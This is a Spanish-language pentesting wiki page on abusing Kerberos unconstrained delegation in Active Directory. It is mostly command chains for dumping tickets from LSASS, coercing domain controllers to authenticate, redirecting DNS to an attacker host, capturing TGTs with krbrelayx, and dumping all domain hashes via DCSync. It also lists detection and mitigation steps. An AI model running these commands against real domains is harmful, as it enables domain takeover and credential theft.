# <span class="translation-source-anchor" id="unconstrained-delegation"></span>Delegación sin restricciones

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="unconstrained-delegation-1"></span>Delegación sin restricciones

Esta es una función que un administrador del dominio puede configurar en cualquier **equipo** del dominio. Entonces, cada vez que un **usuario inicia sesión** en el equipo, se **envía una copia del TGT** de ese usuario **dentro del TGS** proporcionado por el DC **y se guarda en la memoria de LSASS**. Así que, si tienes privilegios de administrador en la máquina, podrás **volcar los tickets e suplantar a los usuarios** en cualquier máquina.

Así que, si un administrador del dominio inicia sesión en un equipo con la función «Delegación sin restricciones» activada y tienes privilegios de administrador local en esa máquina, podrás volcar el ticket y suplantar al administrador del dominio en cualquier lugar (escalada de privilegios en el dominio).

Puedes **encontrar objetos de equipo con este atributo** comprobando si el atributo [userAccountControl](<https://msdn.microsoft.com/en-us/library/ms680832(v=vs.85).aspx>) contiene [ADS_UF_TRUSTED_FOR_DELEGATION](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>). Puedes hacerlo con un filtro LDAP de ‘(userAccountControl:1.2.840.113556.1.4.803:=524288)’, que es lo que hace powerview:

```bash
# List unconstrained computers
## Powerview
## A DCs always appear and might be useful to attack a DC from another compromised DC from a different domain (coercing the other DC to authenticate to it)
Get-DomainComputer –Unconstrained –Properties name
Get-DomainUser -LdapFilter '(userAccountControl:1.2.840.113556.1.4.803:=524288)'

## ADSearch
ADSearch.exe --search "(&(objectCategory=computer)(userAccountControl:1.2.840.113556.1.4.803:=524288))" --attributes samaccountname,dnshostname,operatingsystem

# Export tickets with Mimikatz
## Access LSASS memory
privilege::debug
sekurlsa::tickets /export #Recommended way
kerberos::list /export #Another way

# Monitor logins and export new tickets
## Doens't access LSASS memory directly, but uses Windows APIs
Rubeus.exe dump
Rubeus.exe monitor /interval:10 [/filteruser:<username>] #Check every 10s for new TGTs
```

Carga en la memoria el ticket del administrador (o del usuario víctima) con **Mimikatz** o **Rubeus para un** [**Pass the Ticket**](pass-the-ticket.md).\
Más información: [https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/](https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/)<sup>[[2]](#references)</sup>\
[**Más información sobre la delegación sin restricciones en ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-unrestricted-kerberos-delegation)<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="force-authentication"></span>**Forzar la autenticación**

Si un atacante puede **comprometer un equipo al que se le permite la «Delegación sin restricciones»**, podría **engañar** a un **servidor de impresión** para que **inicie sesión automáticamente** en él y **guarde un TGT** en la memoria del servidor.\
Entonces, el atacante podría realizar un **ataque Pass the Ticket para suplantar** la cuenta de equipo del servidor de impresión del usuario.

Para hacer que un servidor de impresión inicie sesión en cualquier máquina, puedes usar [**SpoolSample**](https://github.com/leechristensen/SpoolSample):

```bash
.\SpoolSample.exe <printmachine> <unconstrinedmachine>
```

Si el TGT es de un controlador de dominio, podrías realizar un [**ataque DCSync**](acl-persistence-abuse/index.html#dcsync) y obtener todos los hashes del DC.\
[**Más información sobre este ataque en ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-dc-print-server-and-kerberos-delegation)<sup>[[10]](#references)</sup>

Aquí puedes encontrar otras formas de **forzar una autenticación:**


{{#ref}}
printers-spooler-service-abuse.md
{{#endref}}

También sirve cualquier otro método de coacción que haga que la víctima se autentique mediante **Kerberos** en tu equipo con delegación sin restricciones. En los entornos modernos, esto suele implicar sustituir el flujo clásico de PrinterBug por mecanismos de coacción basados en **PetitPotam**, **DFSCoerce**, **ShadowCoerce**, **MS-EVEN** o **WebClient/WebDAV**, según qué interfaz RPC esté disponible.

### <span class="translation-source-anchor" id="abusing-a-userservice-account-with-unconstrained-delegation"></span>Abuso de una cuenta de usuario/servicio con delegación sin restricciones

La delegación sin restricciones **no se limita a los objetos de equipo**. Una **cuenta de usuario/servicio** también se puede configurar como `TRUSTED_FOR_DELEGATION`. En ese caso, el requisito práctico es que la cuenta debe recibir tickets de servicio Kerberos para un **SPN de su propiedad**.

Esto da lugar a dos vías de ataque muy comunes:

1. Comprometes la contraseña/el hash de la **cuenta de usuario** con delegación sin restricciones y luego **añades un SPN** a esa misma cuenta.
2. La cuenta ya tiene uno o más SPN, pero uno de ellos apunta a un **nombre de host obsoleto o dado de baja**; volver a crear el **registro DNS A** que falta basta para secuestrar el flujo de autenticación sin modificar el conjunto de SPN.<sup>[[8]](#references)</sup>

Flujo mínimo en Linux:

```bash
# 1) Find unconstrained-delegation users and their SPNs
Get-DomainUser -LdapFilter '(userAccountControl:1.2.840.113556.1.4.803:=524288)' -Properties serviceprincipalname | ? {$_.serviceprincipalname}
findDelegation.py -target-domain <DOMAIN_FQDN> <DOMAIN>/<USER>:'<PASS>'

# 2) If needed, add a listener SPN to the compromised unconstrained user
python3 addspn.py -u '<DOMAIN>\\svc_kud' -p '<PASS>' \
  -s 'HOST/kud-listener.<DOMAIN_FQDN>' --target-type samname <DC_IP>

# 3) Make the hostname resolve to your attacker box
python3 dnstool.py -u '<DOMAIN>\\svc_kud' -p '<PASS>' \
  -r 'kud-listener.<DOMAIN_FQDN>' -a add -t A -d <ATTACKER_IP> <DC_IP>

# 4) Start krbrelayx with the unconstrained user's Kerberos material
#    For user accounts, the salt is usually UPPERCASE_REALM + samAccountName
python3 krbrelayx.py --krbsalt '<DOMAIN_FQDN_UPPERCASE>svc_kud' --krbpass '<PASS>' -dc-ip <DC_IP>

# 5) Coerce the DC/target server to authenticate to the SPN you own
python3 printerbug.py '<DOMAIN>/svc_kud:<PASS>'@<DC_FQDN> kud-listener.<DOMAIN_FQDN>
# Or swap the coercion primitive for PetitPotam / DFSCoerce / Coercer if needed

# 6) Reuse the captured ccache for DCSync or lateral movement
KRB5CCNAME=DC1\\$@<DOMAIN_FQDN>_krbtgt@<DOMAIN_FQDN>.ccache \
  secretsdump.py -k -no-pass -just-dc <DOMAIN_FQDN>/ -dc-ip <DC_IP>
```

Notes:

- Esto resulta especialmente útil cuando el principal con delegación sin restricciones es una **cuenta de servicio** y solo tienes sus credenciales, no ejecución de código en un host unido al dominio.
- Si el usuario objetivo ya tiene un **SPN obsoleto**, volver a crear el **registro DNS** correspondiente puede generar menos ruido que escribir un SPN nuevo en AD.
- Las técnicas recientes centradas en Linux usan `addspn.py`, `dnstool.py`, `krbrelayx.py` y una primitiva de coerción; no es necesario tocar un host Windows para completar la cadena.

### <span class="translation-source-anchor" id="abusing-unconstrained-delegation-with-an-attacker-created-computer"></span>Abuso de la delegación sin restricciones con un equipo creado por el atacante

A menudo, los dominios modernos tienen `MachineAccountQuota > 0` (10 de forma predeterminada), lo que permite a cualquier principal autenticado crear hasta N objetos de equipo. Si además tienes el privilegio de token `SeEnableDelegationPrivilege` (o derechos equivalentes), puedes configurar el equipo recién creado para que sea de confianza para la delegación sin restricciones y capturar TGT entrantes de sistemas privilegiados.<sup>[[1]](#references)</sup>

Flujo general:

1) Crea un equipo que controles

```bash
# Impacket addcomputer.py (any authenticated user if MachineAccountQuota > 0)
addcomputer.py -computer-name <FAKEHOST> -computer-pass '<Strong.Passw0rd>' -dc-ip <DC_IP> <DOMAIN>/<USER>:'<PASS>'
```

2) Haz que el nombre de host falso se pueda resolver dentro del dominio

```bash
# krbrelayx dnstool.py - add an A record for the host FQDN to point to your listener IP
python3 dnstool.py -u '<DOMAIN>\\<FAKEHOST>$' -p '<Strong.Passw0rd>' \
  --action add --record <FAKEHOST>.<DOMAIN_FQDN> --type A --data <ATTACKER_IP> \
  -dns-ip <DC_IP> <DC_FQDN>
```

3) Habilita la delegación sin restricciones en el equipo controlado por el atacante

```bash
# Requires SeEnableDelegationPrivilege (commonly held by domain admins or delegated admins)
# BloodyAD example
bloodyAD -d <DOMAIN_FQDN> -u <USER> -p '<PASS>' --host <DC_FQDN> add uac '<FAKEHOST>$' -f TRUSTED_FOR_DELEGATION
```

Por qué funciona: con la delegación sin restricciones, la LSA de un equipo con la delegación habilitada almacena en caché los TGT entrantes. Si engañas a un controlador de dominio o a un servidor privilegiado para que se autentique en tu host falso, se almacenará su TGT de máquina y podrás exportarlo.

4) Inicia krbrelayx en modo de exportación y prepara el material de Kerberos

```bash
# Older labs often use RC4/NT hashes, but modern domains frequently negotiate AES for machine accounts.
# Prefer supplying the AES key directly, or derive it from the known password+salt if needed.
python3 krbrelayx.py --aesKey <AES256_KEY> -dc-ip <DC_IP>

# Alternative if you know the password and correct Kerberos salt:
python3 krbrelayx.py --krbpass '<Strong.Passw0rd>' --krbsalt '<CASE_SENSITIVE_SALT>' -dc-ip <DC_IP>
```

5) Fuerza la autenticación del controlador de dominio/los servidores hacia tu host falso

```bash
# netexec (CME fork) coerce_plus module supports multiple coercion vectors
# Common options: METHOD=PrinterBug|PetitPotam|DFSCoerce|MSEven
netexec smb <DC_FQDN> -u '<FAKEHOST>$' -p '<Strong.Passw0rd>' -M coerce_plus -o LISTENER=<FAKEHOST>.<DOMAIN_FQDN> METHOD=PrinterBug
```

krbrelayx guardará archivos ccache cuando una máquina se autentique, por ejemplo:

```
Got ticket for DC1$@DOMAIN.TLD [krbtgt@DOMAIN.TLD]
Saving ticket in DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache
```

6) Usa el TGT de máquina del controlador de dominio capturado para realizar DCSync

```bash
# Create a krb5.conf for the realm (netexec helper)
netexec smb <DC_FQDN> --generate-krb5-file krb5.conf
sudo tee /etc/krb5.conf < krb5.conf

# Use the saved ccache to DCSync (netexec helper)
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  netexec smb <DC_FQDN> --use-kcache --ntds

# Alternatively with Impacket (Kerberos from ccache)
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  secretsdump.py -just-dc -k -no-pass <DOMAIN>/ -dc-ip <DC_IP>
```

Notas y requisitos:

- `MachineAccountQuota > 0` permite crear equipos sin privilegios; de lo contrario, necesitas derechos explícitos.
- Para establecer `TRUSTED_FOR_DELEGATION` en un equipo se requiere `SeEnableDelegationPrivilege` (o ser administrador del dominio).
- Asegúrate de que el nombre de tu host falso se resuelva (registro DNS A) para que el controlador de dominio pueda acceder a él mediante su FQDN.
- La coerción requiere un vector viable (PrinterBug/MS-RPRN, EFSRPC/PetitPotam, DFSCoerce, MS-EVEN, etc.). Si es posible, desactiva estos vectores en los controladores de dominio.
- Si la cuenta víctima está marcada como **«La cuenta es confidencial y no se puede delegar»** o es miembro de **Protected Users**, el TGT reenviado no se incluirá en el ticket de servicio, por lo que esta cadena no permitirá obtener un TGT reutilizable.<sup>[[9]](#references)</sup>
- Si **Credential Guard** está habilitado en el cliente/servidor que realiza la autenticación, Windows bloquea la **delegación Kerberos sin restricciones**, lo que puede hacer que las rutas de coerción que de otro modo serían válidas fallen desde la perspectiva del operador.

Ideas para la detección y el fortalecimiento de la seguridad:

- Genera una alerta sobre los eventos 4741 (cuenta de equipo creada) y 4742/4738 (cuenta de equipo/usuario modificada) cuando se establezca UAC `TRUSTED_FOR_DELEGATION`.
- Supervisa las adiciones inusuales de registros DNS A en la zona del dominio.
- Vigila los aumentos repentinos de los eventos 4768/4769 provenientes de hosts inesperados y las autenticaciones de DC en hosts que no son DC.
- Limita `SeEnableDelegationPrivilege` a un conjunto mínimo, establece `MachineAccountQuota=0` cuando sea viable y deshabilita el Print Spooler en los DC. Exige la firma LDAP y la vinculación de canal.

### <span class="translation-source-anchor" id="mitigation"></span>Mitigación

- Limita los inicios de sesión de DA/Admin a servicios específicos
- Establece «La cuenta es confidencial y no se puede delegar» para las cuentas privilegiadas.

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [HTB: Delegate — credenciales de SYSVOL → Kerberoast dirigido → delegación sin restricciones → DCSync para DA](https://0xdf.gitlab.io/2025/09/12/htb-delegate.html)
- [2] [harmj0y – S4U2Pwnage](https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/)
- [3] [ired.team – Compromiso del dominio mediante delegación sin restricciones](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-unrestricted-kerberos-delegation)
- [4] [krbrelayx](https://github.com/dirkjanm/krbrelayx)
- [5] [Impacket addcomputer.py](https://github.com/fortra/impacket)
- [6] [BloodyAD](https://github.com/CravateRouge/bloodyAD)
- [7] [netexec (bifurcación de CME)](https://github.com/Pennyw0rth/NetExec)
- [8] [Praetorian – Delegación sin restricciones en Active Directory](https://www.praetorian.com/blog/unconstrained-delegation-active-directory/)
- [9] [Microsoft Learn – Grupo de seguridad Usuarios protegidos](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/protected-users-security-group)
- [10] [ired.team – Compromiso del dominio mediante el servidor de impresión de DC y la delegación Kerberos](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-dc-print-server-and-kerberos-delegation)

{{#include ../../banners/hacktricks-training.md}}
